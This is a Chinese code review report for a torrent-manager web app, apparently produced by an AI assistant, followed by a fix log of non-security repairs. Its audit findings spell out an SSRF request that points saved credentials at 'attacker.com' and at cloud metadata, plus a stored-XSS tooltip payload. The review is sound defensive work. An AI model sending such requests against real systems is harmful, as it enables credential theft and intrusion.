# TorrentWarden 代码审查报告（首次全量实战审查）

> 审查日期：2026-11-28
> 审查依据：`docs/CODE_REVIEW_GUIDE.md` 第 2 节审查标准、第 5 节评论格式
> 审查范围：`backend/src/**`（24 个文件）、`frontend/src/**`（约 60 个文件）、构建/配置/Dockerfile/数据文件
> 分级：🔴 阻断（必须修复才能合并） · 🟡 建议（应当修复，可协商） · 💭 细节（不阻塞）

---

## 0. 审查说明与总体印象

11-25 已建立审查规范，但当时只交付了文档、未对实际代码做审查。本次补齐这一环：**按规范对全量代码做一次实战审查**。

- 项目**不是 git 仓库**（无 `.git`），因此无法按 diff 增量审查，采用全量静态审查。
- 已执行 `node --check` 遍历后端全部 JS 文件，**语法全部通过**；下文问题均为逻辑/安全/契约缺陷，非语法错误。
- 未运行集成测试（前后端均无 test 脚本），未读取 `backend/config/secret.key` 的内容。
- 代码量约 10,400 行；分层清晰（routes → controllers → services → clients/models），前端 API 调用统一收敛在 `src/api/`，有若干值得推广的好模式（见第 4 节）。

**总体结论：不可合并 / 不可直接上线。** 主要风险集中在三块：

1. **安全边界整体缺失** —— 全站无鉴权、两处 SSRF（其中一处会外泄客户端凭据）、密钥与密文同仓库、一个存储型 XSS 注入点。
2. **数据可靠性** —— 三处「解析失败就静默覆盖文件」、多处未 await 的文件写入与并发竞态、一个会清空标签关联的破坏性操作。
3. **一个确定的运行时崩溃** —— qBittorrent 增量同步接口取值写错，导致所有 qB 实例的增量刷新必然抛异常。

建议按第 5 节路线图分三批修复，优先处理 P0。

---

## 1. 🔴 阻断项（11 项，必须修复）

### 安全类

#### 🔴 [安全/认证] 全站 API 无任何鉴权
**定位**：`backend/src/app.js:15-23`、`backend/src/routes/*.js` 全部路由

**问题/影响**：`app.use('/api', routes)` 之前没有任何认证中间件。CORS 只约束浏览器跨域，**不阻止 curl / 脚本直接请求**。任何能访问该端口的人都能：列出并修改所有实例、删除种子（含 `deleteData` 删除磁盘文件）、移动种子到任意路径、替换 tracker、修改缓存配置、增删改导航项。配合下面的 SSRF 还可进一步探测内网。

**建议**：在 `/api` 上挂统一鉴权中间件（至少 API Token / Basic，生产建议登录态 + session）；`POST /api/instances/test` 与所有写操作重点保护；服务绑定内网或由反向代理统一加认证。

---

#### 🔴 [安全/SSRF] `/api/instances/test` 可外泄已保存的客户端凭据并探测内网
**定位**：`backend/src/services/instance.service.js:158-201`、`backend/src/routes/instance.routes.js:18`

**问题/影响**：`testConnection()` **没有调用 `validateInstanceData()`**，`host`/`port`/`urlBase` 完全不校验。更严重的是带 `id` 时（第 165-176 行）：

```js
config = { ...existing, ...formData, password: (formData.password !== undefined && formData.password !== '')
  ? formData.password : existing.password };
```

它把**已保存实例的明文密码**与攻击者指定的新 `host` 组合，再交给 `clientFactory.getClient()` 发起带 Basic Auth / 登录表单的请求。攻击者只需 `POST /api/instances/test {"id":"<任一实例id>","host":"attacker.com", ...}` 即可让服务端把下载客户端账号密码发到自己服务器；把 host 换成 `127.0.0.1` / `169.254.169.254` 即可做内网端口探测与云元数据读取。

**建议**：测试连接同样走 `validateInstanceData`；对 host 解析后的 IP 做私有/环回/链路本地黑名单；**禁止在带 `id` 时覆盖 host/port**（只能测试已存配置），需要测试新配置则禁止传 `id`、不携带已存密码；axios 禁止自动跟随重定向或逐跳校验。

---

#### 🔴 [安全/SSRF] 图标下载与 favicon 抓取未校验目标地址
**定位**：`backend/src/models/navigation.model.js:85-106`（`downloadIconFromUrl`）、`:109-139`（`syncRemoteIcons`，**服务启动时自动执行**）、`:142-148`（`downloadIcon`）；入口 `backend/src/controllers/navigation.controller.js:11-33`

**问题/影响**：`iconUrl`、`domains[0]` 来自请求体，只校验「非空字符串」，随后被 `axios.get()` 直接请求，未限制协议、未禁止内网地址、未限制重定向；响应内容还会写入磁盘。`syncRemoteIcons()` 在 `loadNavigation()` 中随启动执行，意味着只要数据文件里有一条恶意 URL，**每次重启都会自动发起内网请求**。

**建议**：只允许 http/https 且解析后 IP 不在私有/环回/链路本地段；限制响应大小与 Content-Type；禁止或逐跳校验重定向；写入文件名做白名单（不要直接用 URL 末段拼路径）。

---

#### 🔴 [安全/密钥] 密钥与密文同仓库、无 .gitignore、密钥文件权限 644
**定位**：`backend/config/secret.key`（实测 `-rw-r--r--`）、`backend/data/clients.json`、`backend/src/utils/crypto.js:37-48`

**问题/影响**：项目**没有任何 `.gitignore` / `.dockerignore`**。仓库里同时存在 64 位主密钥 `secret.key` 和用它加密的 `clients.json`（含 3 个实例的加密密码与内网 IP）——拿到仓库副本即可解密全部密码，加密等于形同虚设。`writeFileSync(..., { mode: 0o600 })` 只在**新建文件**时生效，对已存在的 644 文件不会改权限，同机其他用户可直接读取。

**建议**：**立即轮换 `APP_SECRET` 并重新录入所有实例密码**（现有密文视为已泄露）；新增 `.gitignore`（至少 `config/secret.key`、`data/*.json`、`node_modules/`、`dist/`）；密钥改由环境变量 / 挂载卷注入，不落仓库；启动时检查并 `chmod 600`；`clients.json` 换为不含真实 IP 的示例数据。

---

#### 🔴 [安全/XSS] ECharts tooltip 把不可信内容拼进 HTML
**定位**：`frontend/src/views/DashboardPage.vue:120-131`（`${p.seriesName}`）、`:169-184`（`${host}`）

**问题/影响**：项目全局没有 `v-html`/`innerHTML`（这点做得好），但这里是等价的注入点：`seriesName` 由 `` `${inst.name}-下载` `` 生成（实例名用户可控），`host` 来自 tracker URL（外部数据），二者未转义就拼进 ECharts tooltip 的 `formatter` 返回字符串，默认按 HTML 渲染。把实例命名为 `<img src=x onerror=...>` 即可在仪表盘触发存储型 XSS。

**建议**：对插入值做 HTML 转义，或设置 `tooltip.renderMode: 'richText'` 并改用文本；后端同时对 `name` 增加长度与字符白名单校验。

---

#### 🔴 [安全/路径穿越] `createCategory` 的 savePath 漏掉校验
**定位**：`backend/src/services/torrent.service.js:317-322` → `backend/src/clients/QBittorrentClient.js:380-385`

**问题/影响**：`addTorrent`（第 214 行）和 `moveTorrents`（第 290 行）都调用了 `isValidSavePath()`，唯独 `createCategory(name, savePath)` 把用户输入的 `savePath` 直接传给 qB 的 `createCategory` API，qB 会据此创建/移动目录。可传绝对路径或 `../` 越权写到下载目录之外。这正是指南 2.1 B 要求「把 `isValidSavePath` 推广到所有路径入口」却没落实的一处。

**建议**：`createCategory` 复用 `isValidSavePath(savePath)`；顺带补上 `replaceTrackers` 的 `oldTracker` / `newTracker` URL 校验。

---

### 正确性类

#### 🔴 [正确性] `getSyncMainData()` 取值写错，qB 增量接口必然抛异常
**定位**：`backend/src/clients/QBittorrentClient.js:51-73`（第 53-54 行）

**问题/影响**：`request()` 第 30 行已经 `return res.data`，返回的是 qBittorrent 的 JSON 响应体；`getSyncMainData` 又写了 `const data = res.data;`，得到 `undefined`，紧接着 `data.full_update` / `data.torrents_removed` 必然抛 `TypeError`。影响 `GET /api/torrents/all/incremental` 与 `GET /api/instances/:id/torrents/incremental` 对所有 qB 实例返回 500；前端 `incrementalEnabled` 默认 `true`（`stores/torrents.js:47`），于是每次刷新都失败并回退全量（`:227-230`），性能退化且日志刷屏。

**建议**：改为 `const data = res;`（或让 `request` 返回完整 response 并统一调整）；补一个 mock 单测覆盖 `full_update` / `rid` / `torrents_removed` 三个字段。

---

#### 🔴 [数据损坏] `renameTag` 会清空所有种子的标签关联
**定位**：`backend/src/clients/QBittorrentClient.js:410-413`

**问题/影响**：实现为 `deleteTag(oldName)` + `createTag(newName)`。qB 的 `deleteTags` 会**从所有种子上移除该标签**，而 `createTags` 只是创建一个空标签，不会把标签挂回任何种子。重命名标签 = 不可逆地丢失全部相关种子的标签数据。

**建议**：先查出带旧标签的所有 hash，对每个 hash 执行 `removeTags(old)` + `addTags(new)`；补一条能复现该 bug 的回归测试。

---

#### 🔴 [正确性] `__all__` 视图批量操作按 hash 分组，辅种场景漏操作
**定位**：`frontend/src/stores/torrents.js:427-437`、`frontend/src/stores/torrents.js:334-336`、`:343-351`

**问题/影响**：同一 infohash 在多个实例同时做种，正是本项目「辅种管理」要处理的核心场景。但 `executeAction` 用 `hashToInstance.set(t.hash, t.instanceId)`，以 hash 为键会被最后一个实例覆盖，只向其中一个实例下发 start/stop/remove；`selectedHashes` 也只存 hash，丢失实例归属。反过来 `_applyLocalAction`（第 344 行 `hashSet.has(t.hash)`）又会**错误地把所有实例上的同名种子一起乐观更新**。结果是批量暂停/删除只对部分实例生效，UI 与实际状态不一致，删除数据时可能漏删。

**建议**：全流程改用 `uniqueKey`（`instanceId:hash`，后端 `attachInstanceInfo` / `getByHashes` 已提供）作为选中与分组依据，或统一改为 `[{ instanceId, hashes[] }]` 结构，与后端契约对齐。

---

### 数据可靠性类

#### 🔴 [数据丢失] 配置/数据文件解析失败时静默覆盖原文件
**定位**：`backend/src/utils/config.js:22-37`、`backend/src/models/navigation.model.js:16-29`、`backend/src/models/instance.model.js:16-28`

**问题/影响**：三处 `catch` 都吞掉异常并**把默认/空内容写回原文件**：
- `config.js`：JSON 解析失败 → 写默认配置覆盖 `settings.json`；
- `navigation.model.js`：解析失败 → `navigationItems = []` 并写入 `'[]'` 覆盖 `navigation.json`；
- `instance.model.js`：读取/解密失败 → `instances = []`，之后任意 `create` 会 `saveInstances()` 覆盖 `clients.json`。

一次手改配置时的格式错误，或一次密钥轮换失败，就会**永久丢失全部导航项 / 实例配置**，且无日志、无备份、无告警。

**建议**：区分「文件不存在」（可创建默认）与「文件存在但解析/解密失败」（应抛错并拒绝启动，或先备份为 `.bak` 再报警）；写入采用临时文件 + `rename` 原子替换；上线前加备份机制。

---

#### 🔴 [并发/数据丢失] 文件写入未 await，且并发写互相覆盖
**定位**：`backend/src/models/instance.model.js:61, 89, 106`；`backend/src/models/navigation.model.js:187`

**问题/影响**：`saveInstances()` / `saveNavigation()` 是 async，但 `create` / `update` / `delete` 中**均未 await**（`navigation.model.js` 的 `delete` 是唯一没 await 的那个，其余方法都正确 await 了）。写失败会变成 unhandled rejection（Node 默认行为会终止进程）；多个并发请求各自基于内存快照写同一文件，后写覆盖先写，直接丢失刚新增的实例或导航项。

**建议**：所有写操作补 `await`；用模块级写队列（Promise chain）串行化文件写入，或在写入前重新读取并合并，避免 last-write-wins。

---

## 2. 🟡 建议项（应当修复，可协商）

### 2.1 错误处理与契约

| # | 定位 | 问题 | 建议 |
| --- | --- | --- | --- |
| 1 | `torrent.service.js:61-69` | `withClient` 中 `catch(e){ throw e }` 无意义 rethrow（指南 2.1 A 点名的现状） | 直接删掉 try/catch |
| 2 | `torrent.service.js:17-59, 187-370` | 所有 `validate*` 抛普通 `Error`，无 `status`，统一错误处理只能映射成 **HTTP 500**；仅 `getInstanceOrThrow` 的禁用分支带了 `403` | 抽 `createHttpError(msg, status)`，校验失败统一 400 |
| 3 | `utils/crypto.js:68-79` | `decrypt` 无 try/catch，密钥轮换或密文被篡改时 `decipher.final()` 抛错 → 与阻断项「静默清空实例」叠加 | 捕获后明确报错并拒绝启动，而不是让上层误判为「空数据」 |
| 4 | `torrent.routes.js:45-52` | `handleMulterError` 直接 `res.status().json()`，绕过统一错误处理（违反指南 2.4 后端专项） | 改为 `next(err)` 交给 `error.handler.js` |
| 5 | `error.handler.js:2-5, 38-39`；`torrent.service.js:142` | 打印完整 stack；`err.message` 与下游客户端错误信息原样回显给前端（仅按长度截断，未转义/未过滤敏感字段） | 生产日志脱敏；对外统一文案，内部错误只记日志 |
| 6 | `routes/torrent.routes.js:33-42`；`torrent.service.js:207-221` | multer 只校验 `.torrent` 扩展名不校验内容；`urls` 未限制协议、长度与换行（qB 用换行分隔多个 URL，可注入多条） | 校验文件魔数；`urls` 限制 `magnet:` / `http(s):` 协议并限制条数 |
| 7 | `torrent.service.js:299-307` | `oldTracker` 完全未校验（可为任意对象），`newTracker` 只校验非空字符串、未校验 URL 格式 | 两者都按 URL 白名单校验 |
| 8 | `client.factory.js:25-27` | 未知 `type` 静默降级为 `QBittorrentClient` | 显式 `switch` + 抛错 |
| 9 | `config.js:46-55` + `config.controller.js:23-25` | `Object.assign(current, patch)` 无字段白名单；`Number('Infinity')` 能通过 `!isNaN && >0` 校验，写入后 `JSON.stringify` 变 `null` → 配置文件损坏 | 白名单 + `Number.isFinite` + 上下限 |

### 2.2 死代码与占位注释（指南 2.2 A 明确点名）

| # | 定位 | 问题 |
| --- | --- | --- |
| 10 | `torrent.service.js:83-115` 与 `aggregate.service.js:7, 72-98` | `transmissionSnapshots` / `updateTransmissionSnapshot` **重复定义两份，且经全局搜索确认从未被调用**；Map 条目也无过期清理 → 死代码 + 内存残留 |
| 11 | `torrent.service.js:120`（`// 原有方法...`）、`:185`（`// 其余方法保持不变...`） | 提交里残留历史占位注释 |
| 12 | `instance.service.js:4`、`client.factory.js:3`、`stores/torrents.js:23`、`OverviewList.vue:187`（`// 新增导入`）；`torrent.routes.js:66`（`// 新增路由`）；`api/torrents.js:23,63`、`api/navigation.js:7`（`// 新增`） | 「新增」类注释在合并后失去意义，属历史痕迹 |
| 13 | `frontend/src/constants/index.js`（0 行）、`utils/index.js`(1)、`stores/index.js`(2)、`api/index.js`(4) | 空/近空 barrel 文件，未被引用则删除 |
| 14 | `stores/instances.js:139` | `if (this.currentId === id)` 在前文第 128 行已被改写，此分支永远为 false（冗余死代码） |

### 2.3 性能

| # | 定位 | 问题 | 建议 |
| --- | --- | --- | --- |
| 15 | `aggregate.service.js:133, 155`；`navigation.service.js:62` | 各实例互不依赖却串行 `for...of await`（指南 2.2 C 点名）；同文件 `refreshInstanceStats:118` 已用 `Promise.all` 👍 | 统一 `Promise.all` |
| 16 | `QBittorrentClient.js:150-163`（`setFileWanted`）、`:356-374`（`replaceTrackers`）；`TransmissionClient.js:401-409, 412-420` | 循环内逐个发请求（N+1），且 `getTags()` 为收集标签全量拉 `getTorrents()` | 批量接口 / `Promise.all` / 减少全量拉取 |
| 17 | `navigation.service.js:62-80` | 三重循环（种子 × 导航项 × 域名）+ 热循环里反复 `new URL()` | 预建 host → item 索引 Map |
| 18 | `TransmissionClient.js:48-52` | 超时自动重试**非幂等写操作**（`torrent-add` / `torrent-remove`），超时不代表未执行成功 | 只对读操作重试，写操作需幂等键或人工确认 |
| 19 | `stores/torrents.js:300-308` | `_mergeIncremental` 对每个变化种子 `newList.findIndex(...)`，O(n²) | 先建 `uniqueKey → index` Map |
| 20 | `aggregate.service.js:408`；`:33-40` | `seed.name.toLowerCase()` 无空值防御；`extractTrackerHost` catch 时返回原始字符串当 host，造成误匹配 | 空值防御；解析失败返回 `null` |
| 21 | `DashboardPage.vue:34` | `import * as echarts from 'echarts'` 全量引入，打包体积大 | 按需引入 `echarts/core` + 所需图表/组件 |
| 22 | `DashboardPage.vue:246-251`；`CrossSeedPage.vue:17,152-155` | 5s 定时器无 in-flight 保护，慢请求会并发堆积；辅种搜索**无防抖**、无 stale-response 保护（对比 `ClientToolbar.vue:252` 已有 300ms 防抖 👍） | 加 `inFlight` 标志 / 请求序号；搜索统一走防抖 |
| 23 | `App.vue:5-10` | 用 `v-if/v-else-if` 切页，切走即销毁组件 → 滚动位置、筛选、展开状态全丢失，每次切回重新全量请求（仪表盘速度历史也清零） | 用 `<KeepAlive>` 或引入路由 |

### 2.4 前端状态与资源

| # | 定位 | 问题 | 建议 |
| --- | --- | --- | --- |
| 24 | `composables/useAsyncLoad.js:23-25, 55-60` | 模块级全局 `cache` 的 key **只由参数生成、不含 fetcher 标识**；不同接口相同参数会互相串数据，且 `data.value = cached.data` 共享引用（一处修改污染全局缓存）。目前只有 `FileList.vue:58` 一个调用者，风险尚未暴露，但设计缺陷应修 | key 加入 fetcher 标识；缓存值做浅拷贝 |
| 25 | `useAsyncLoad.js:49-90` | 无请求序号 / AbortController → 参数快速变化时旧响应覆盖新数据；`watch` 无清理，组件卸载后仍给 ref 赋值（违反指南 2.4「卸载时清理请求」） | 加序号比对 + `onScopeDispose` 取消 |
| 26 | `ClientToolbar.vue:242, 252-262` | `searchDebounceTimer` 无 `onBeforeUnmount` 清理；且 `handleSearchClear()` **没有 `clearTimeout`**，清空输入框后 pending 的 debounce 仍会把旧关键词写回 store | 两处都补清理 |
| 27 | `api/torrents.js:45, 48, 57, 60` | `renameCategory` / `deleteCategory` / `renameTag` / `deleteTag` 把用户可控的名称直接拼进 URL，未 `encodeURIComponent`（含 `/`、`?`、`#` 会打到错误端点） | 统一编码路径参数 |
| 28 | `stores/torrents.js:463-469` | 操作已成功后，`await fetchTorrents(...)` 失败会把列表**回滚到操作前**，尽管服务端已生效 | 把刷新失败与操作失败分开处理 |
| 29 | `stores/torrents.js:152` | `_pendingRequests` 的 key 含 `silent` 布尔值，同一实例 silent/non-silent 请求被视为不同请求并发执行，去重失效 | key 去掉 silent |
| 30 | `stores/instances.js:154-157` | `setDefaultView` 静默吞后端错误，但本地状态已改 → 前后端不一致；`fetchInstances:30-71` 无 catch，而 `ClientPage.vue:124-129` / `DashboardPage.vue:246-251` 的 `onMounted` 也未 try/catch → 未捕获的 Promise rejection | 失败回滚本地状态；入口统一捕获 |
| 31 | `stores/torrents.js:44, 48, 516, 533` | `autoRefreshTimer` 放进 Pinia state；`_summaryRequestPromise` / `_crossSeedRequestMap` 动态挂在 store 实例上（未在 state 声明） | 移到模块级变量或非响应式字段 |
| 32 | `views/NavigationPage.vue:73` | `window.open(item.domains[0])` 未校验协议白名单（已正确带 `noopener,noreferrer` 👍） | 仅允许 `http(s):` |
| 33 | `AddTorrentDialog.vue:38, 77` | 原生 `<input type="file">` 关闭对话框时只清 `file.value`，未清 DOM 的 `value` → 再次选同一文件不触发 change | 绑定 ref 并重置 `input.value = ''` |
| 34 | `ClientSettingsDialog.vue:197-203` | `getAppConfig().then(config => config.cache.ttl.xxx)` 无结构防御，且 `.catch(() => {})` 静默吞错 | 可选链 + 明确提示 |

### 2.5 部署与工程化

| # | 定位 | 问题 |
| --- | --- | --- |
| 35 | `backend/Dockerfile` | 以 root 运行（缺 `USER node`）；无 `.dockerignore`（`COPY frontend/ ./` 会把本地 `node_modules` 带入构建阶段）；只 `COPY backend/src`，未 COPY `config/` 与 `data/` → 容器启动后 `secret.key` 与 `clients.json` 均为空，实例列表丢失 |
| 36 | `navigation.model.js:12` vs `app.js:20` | `ICON_DIR` 指向 `frontend/src/assets/siteicons`，而静态服务暴露的是 `backend/data/icons`，**两处目录不一致**；容器中该路径解析到 `/frontend/...`，图标功能在生产基本不可用 |
| 37 | `backend/src/index.js` | 无 `unhandledRejection` / `uncaughtException` / SIGTERM 优雅关闭处理 |
| 38 | `backend/package.json`、`frontend/package.json` | 均无 `lint` / `test` 脚本，无 ESLint/Prettier 配置，无任何测试文件（与指南第 6 节现状一致） |

---

## 3. 💭 细节项（不阻塞）

- `ContextMenu.vue:10`、`CrossSeedDetailPanel.vue:64`、`OverviewList.vue:9` 使用 `index` 作为 `:key`，列表顺序变化时组件会错误复用；建议改用稳定业务键。其余 `v-for` 均有稳定 `:key`（已全量核查）。
- `utils/format.js:1-10`：`formatSize` 对 `NaN` / 非数值未防御，`value.toFixed` 可能抛错。
- `main.js:21-34`：`click-outside` 指令只有 `mounted`/`unmounted`，没有 `updated` 钩子；若传内联箭头函数，会捕获旧闭包（stale closure）。清理逻辑本身是正确的 👍。
- `useResizable.js:44`：`cancelAnimationFrame(rafId)` 后未把 `rafId` 置 `null`（无害，但易误导）。
- `ClientSettingsDialog.vue:81, 88`：UI 中仍有「分类设置（占位）」「标签设置（占位）」占位区块。
- `app.js:15`：`ALLOWED_ORIGINS?.split(',')` 未 `trim()`，配置 `"a.com, b.com"` 时第二项会匹配失败。
- CORS 未配置 `credentials`，未来若引入 cookie 鉴权需同步调整。

---

## 4. 👍 值得肯定的好模式（请保持并推广）

1. **密码脱敏做得干净** —— `instance.service.js:66-68 / 98-100 / 128-130 / 152-154` 统一 `delete safe.password` + `hasPassword: !!inst.password`，明文密码从不离开后端。这是全项目最值得推广的模式。
2. **并发意识** —— `torrent.service.js:135`（`getAllTorrents`）、`aggregate.service.js:118`（`refreshInstanceStats`）、`aggregate.service.js:212, 265` 都用了 `Promise.all`；`QBittorrentClient.js:9, 51-72` 用 `syncQueue` 串行化保护增量 `rid`，思路正确（只是取值写错）。
3. **配置更新白名单** —— `config.controller.js:17-29` 用 `allowedKeys` 限制可写字段并做数值校验，变更后主动 `invalidateAllCache()`。
4. **路径校验函数本身写得对** —— `torrent.service.js:71-79` 的 `isValidSavePath` 拒绝绝对路径、`..`、NUL、盘符、UNC；缺的只是覆盖所有入口。
5. **统一分层与错误通道** —— `asyncHandler`（`utils/asyncHandler.js`）包装所有异步路由；`error.handler.js` 对 axios 错误分类映射 502/504/超时；controllers 只做取参与响应。
6. **前端 API 收敛** —— 全项目只有 `api/http.js` 引入 axios，组件内无散落请求；`http.js` 拦截器统一弹错。
7. **图标不外链** —— `NavigationCard.vue:78-83` 的 `getIconUrl` 只查本地 `iconMap`，不把外部 URL 塞进 `<img src>`，避免了外部追踪；`window.open` 带 `noopener,noreferrer`。
8. **资源清理规范** —— `DashboardPage.vue:253-263` 完整清理定时器、`resize` 监听并 `dispose()` 两个图表；`useResizable.js:56`、`main.js:30-33` 同样正确。
9. **前后端契约一致** —— 分页上限均为 200（`constants/config.js:14` / `aggregate.controller.js:53`）；`uniqueKey` 格式前后端统一。
10. `node --check` 遍历后端全部 JS 文件 100% 通过，无语法错误。

---

## 5. 修复优先级路线图

> 沿用 `CODE_REVIEW_GUIDE.md` 第 6 节「先让机器守住底线，再让人聚焦设计」的节奏。

**P0 — 上线前必须完成（安全 + 数据安全）**
1. 轮换密钥、加 `.gitignore`、修复文件权限（阻断项 4）
2. 全站鉴权中间件（阻断项 1）
3. 堵住两处 SSRF、禁止凭据外泄（阻断项 2、3）
4. 修「解析失败静默覆盖」与「未 await + 并发写」（阻断项 10、11）
5. 修 `getSyncMainData` 取值（阻断项 6）

**P1 — 本迭代内完成（正确性 + 数据损坏）**
6. `renameTag` 保留标签关联、`createCategory` 补路径校验、ECharts 转义、`__all__` 用 uniqueKey 分组（阻断项 5、7、8、9）
7. 统一校验错误状态码、删除无意义 rethrow 与死代码、补齐入参校验（建议项 1-9、10-14、27）
8. 补资源清理与请求竞态防护（建议项 24-30）

**P2 —  Quality 迭代**
9. 串行 await → `Promise.all`、N+1 批量化、O(n²) 优化（建议项 15-23）
10. 部署与工程化：Dockerfile 非 root / `.dockerignore` / COPY 数据目录、统一图标目录、优雅关闭（建议项 35-38）

**门禁落地（按指南第 6 节顺序）**
- 第 1 步：`npm i -D eslint prettier`，加 `lint` 脚本，先对新增/修改文件生效。
- 第 2 步：`node:test`（后端零依赖）或 `vitest`，**首批单测优先覆盖**：`utils/crypto.js`、`utils/config.js`（含「文件损坏不覆盖」回归用例）、`services/torrent.service.js` 的 `isValidSavePath` / `validateHash`、`QBittorrentClient.getSyncMainData`（本次崩溃点的回归用例）、`instance.service.getInstancesWithVersion` 脱敏。
- 第 3 步：CI（lint + test + build）+ 分支保护 + CODEOWNERS + PR 模板。
- 第 4 步：把本次报告中反复出现的模式（路径校验漏用、catch 吞异常、未 await 异步写）回填到 `CODE_REVIEW_GUIDE.md` 的自检清单。

---

## 6. 审查者备注

- 本报告遵循指南 5.3 的自我约束：能交给 lint 的格式问题一律不列为评论；不确定的意图以提问方式标注（例如 `setDefaultView` 静默吞后端错误是有意为之还是遗漏，建议作者确认）。
- 所有 🔴 均已给出可执行的修复方向；修复后建议按指南 3.1 走「修改迭代 → 重新审查增量」流程，并针对每个 bug 补一条回归测试。
- 本次为**静态全量审查**，未做动态渗透测试与集成测试；SSRF / XSS 的影响判断基于代码路径分析，建议修复后在测试环境做一次针对性验证。

---

## 7. 修复执行记录（2026-11-28 同日后续）

> **用户决定：「安全类」暂时不修复。** 本轮只处理非安全类的 5 个 🔴 阻断项。
> 第 1-6 节为原始审查结论，**保持不变**；本节只记录代码状态。

### 7.1 按用户决定暂缓（未改动任何代码）

| 项 | 定位 | 状态 |
| --- | --- | --- |
| 全站 API 无鉴权 | `backend/src/app.js:15-23` | ⏸ 暂缓 |
| `/api/instances/test` 凭据外泄 + 内网探测 | `instance.service.js:158-201` | ⏸ 暂缓 |
| 图标下载 / favicon SSRF（含启动自动触发） | `navigation.model.js:85-148` | ⏸ 暂缓 |
| 密钥与密文同仓库、无 `.gitignore`、密钥 644 | `config/secret.key`、`utils/crypto.js` | ⏸ 暂缓 |
| ECharts tooltip 存储型 XSS | `DashboardPage.vue:120-131, 169-184` | ⏸ 暂缓 |
| `createCategory` savePath 路径穿越 | `torrent.service.js:317-322` | ⏸ 暂缓 |

⚠️ `navigation.model.js` 本轮因数据可靠性修复被改动，但 **`downloadIconFromUrl` / `syncRemoteIcons` / `downloadIcon` 三个函数体一行未动**（包括启动时自动同步远程图标）。SSRF 风险与「启动即自动触发」的行为仍然存在。

### 7.2 本轮已修复（5 项 🔴）

| 项 | 文件 | 改动摘要 |
| --- | --- | --- |
| `getSyncMainData` 取值写错 | `clients/QBittorrentClient.js:53-54` | 去掉多余的 `.data`，直接使用 `request()` 已返回的响应体；`full_update` / `changedHashes` / `removedHashes` / `rid` 恢复正常 |
| `renameTag` 清空标签关联 | `clients/QBittorrentClient.js:410-413` | 改为「查出带旧标签的 hash → 批量 `addTags(new)` → 批量 `removeTags(old)` → 删除已无关联的旧标签」，不再 delete + create |
| 解析失败静默覆盖原文件 | `utils/config.js`、`models/instance.model.js`、`models/navigation.model.js`、`index.js` | 区分 ENOENT（可创建默认）与「文件存在但读取 / 解析 / 解密失败」（抛错并阻止服务启动，**绝不回写**）；`index.js` 启动预热 `getConfig()` 让损坏配置立即失败；解密失败单独报错，避免被误判为空数据 |
| 异步写未 await + 并发写覆盖 | `models/instance.model.js`、`models/navigation.model.js`、`services/instance.service.js`、`controllers/navigation.controller.js` | 两个 model 的 `create/update/delete` 改为 async 并 `await saveXxx()`；6 个调用点补 await；新增模块级串行写队列（入队即序列化快照，队列自身吞错以免后续写入被永久阻塞，调用方仍能感知写失败） |
| `__all__` 批量操作按 hash 分组 | `stores/torrents.js`、`TorrentTable.vue`、`ClientToolbar.vue`、`ReplaceTrackerDialog.vue`、`MoveTorrentDialog.vue` | 选中状态由 `selectedHashes`(hash) 改为 `selectedKeys`(uniqueKey)；新增 `selectedHashes` getter 供两个对话框继续取真实 hash；`executeAction` 按 `targets[].instanceId` 分组，辅种场景每个实例都下发；`_applyLocalAction` 改用 uniqueKey 判定，乐观更新与服务端一致；`_syncSelected` 顺带清理失效选中项 |

附带修正：`handleStartAllInstance` 现在传 uniqueKey 列表，`__all__` 视图下的「全部开始」也会正确覆盖所有实例。

### 7.3 验证结果

- **回滚点**：项目无 `.git`，改码前已完整备份至 `.workbuddy/backups/2026-11-28/`（147 个源码文件）。
- `node --check` 遍历后端全部 JS 文件：**通过**。
- 前端 `npm run build`（vite 5.4.21）：**成功**，2354 个模块，19.92s。仅两条无害警告：glob 的 `as` 选项已弃用、主 chunk 2.49MB（对应建议项 21：ECharts 全量引入）。
- 7 个针对性回归用例（脚本置于 `.workbuddy/backups/2026-11-28/regression.mjs`）：**全部 PASS**
  1. `getSyncMainData` 正确解析 `full_update` / `changedHashes` / `removedHashes` 并推进 `rid`；
  2. `renameTag` 调用顺序与 hash 集合正确，未命中标签的种子不受影响；
  3-5. 三个数据文件在 JSON 损坏时均抛错，且**原文件内容逐字节不变**；
  6. 配置文件不存在时仍能正常创建默认配置（未误伤正常路径）；
  7. 3 个并发创建全部落盘，无 last-write-wins 丢失。
- 未修改任何安全类代码；未运行集成测试（项目仍无 test 脚本）。

### 7.4 仍待处理

- **安全类 6 项（用户决定暂缓，上线前必须完成）** —— 尤其是密钥轮换、鉴权、两处 SSRF。
- 第 2 节 38 条 🟡、第 3 节 8 条 💭 本轮**均未处理**。
- 建议把本次回归脚本整理为正式单测纳入 `backend`，并按第 5 节门禁落地 ESLint + CI。
